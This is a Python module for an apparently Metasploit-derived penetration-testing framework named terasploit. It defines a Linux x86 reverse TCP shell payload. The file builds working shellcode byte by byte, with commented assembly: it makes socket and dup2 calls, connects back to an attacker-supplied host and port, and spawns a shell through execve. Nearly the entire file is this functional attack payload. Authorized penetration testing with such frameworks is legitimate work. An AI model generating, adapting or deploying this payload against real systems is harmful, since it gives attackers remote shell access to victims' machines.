import ipaddress
import struct
from collections.abc import Sequence

from libs.arch import ARCH_X86
from libs.platform import PLATFORM_LINUX
from terasploit.module.payload import (
    SINGLE,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload):
    """Linux x86 Command Shell, Reverse TCP Inline."""

    NAME: str = "Linux x86 Command Shell, Reverse TCP Inline."
    DESCRIPTION: str = "Connect back to attacker and spawn a command shell (Linux x86)"
    AUTHOR: Sequence = ["Ramon de C Valle", "joev", "4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.1"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        "modules/payloads/singles/linux/x86/shell_reverse_tcp.rb",
    ]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.ReverseTCP
    CACHED_SIZE: int = 68
    ARCH: Sequence = [ARCH_X86]
    PLATFORM: Sequence = [PLATFORM_LINUX]
    OPTIONS: Sequence[str] = ["LHOST", "LPORT", "SHELL"]

    def generate(self, ctx) -> bytes | str:
        """Generate the payload."""
        shell = ctx.get_option("SHELL")

        remainder = len(shell.encode("utf-8")) % 4
        if remainder == 0:
            remainder = 4

        packed_host = struct.pack(">I", int(ipaddress.IPv4Address(ctx.get_option("LHOST"))))
        packed_port = struct.pack(">H", int(ctx.get_option("LPORT")))

        shell_padded = ("/" * (4 - remainder)) + shell
        shell_bytes = shell_padded.encode("utf-8")
        shellcode = b"".join(b"\x68" + shell_bytes[i : i + 4][::-1] for i in range(len(shell_bytes) - 4, -1, -4))

        payload = [
            b"\x31\xdb",  #   xor ebx,ebx
            b"\xf7\xe3",  #   mul ebx
            b"\x53",  #   push ebx
            b"\x43",  #   inc ebx
            b"\x53",  #   push ebx
            b"\x6a\x02",  #   push byte +0x2
            b"\x89\xe1",  #   mov ecx,esp
            b"\xb0\x66",  #   mov al,0x66 (sys_socketcall)
            b"\xcd\x80",  #   int 0x80
            b"\x93",  #   xchg eax,ebx
            b"\x59",  #   pop ecx
            b"\xb0\x3f",  #   mov al,0x3f (sys_dup2)
            b"\xcd\x80",  #   int 0x80
            b"\x49",  #   dec ecx
            b"\x79\xf9",  #   jns 0x11
            b"\x68" + packed_host,  #   push ip addr
            b"\x68\x02\x00" + packed_port,  #   push port
            b"\x89\xe1",  #   mov ecx,esp
            b"\xb0\x66",  #   mov al,0x66 (sys_socketcall)
            b"\x50",  #   push eax
            b"\x51",  #   push ecx
            b"\x53",  #   push ebx
            b"\xb3\x03",  #   mov bl,0x3
            b"\x89\xe1",  #   mov ecx,esp
            b"\xcd\x80",  #   int 0x80
            b"\x52",  #   push edx
            shellcode,
            b"\x89\xe3",  #   mov ebx,esp
            b"\x52",  #   push edx
            b"\x53",  #   push ebx
            b"\x89\xe1",  #   mov ecx,esp
            b"\xb0\x0b",  #   mov al,0xb (execve)
            b"\xcd\x80",  #   int 0x80
        ]

        return b"".join(payload)
